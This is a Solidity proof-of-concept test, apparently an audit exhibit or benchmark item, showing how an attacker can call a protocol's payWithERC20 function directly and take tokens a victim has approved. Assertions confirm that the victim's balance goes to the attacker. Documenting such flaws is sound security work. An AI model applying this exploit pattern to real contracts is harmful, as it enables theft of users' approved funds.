// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        // Admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim gets tokens and approves protocol (normal setup)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        // Register measurement before funds move
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Attacker front-runs victim's createAgentWithToken by calling payWithERC20 directly
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1000e18, VICTIM, ATTACKER);

        // Assert harmful outcome: victim lost tokens, attacker gained
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim should have lost tokens");
        assertEq(mockToken.balanceOf(ATTACKER), 1000e18, "attacker should have gained tokens");
    }
}
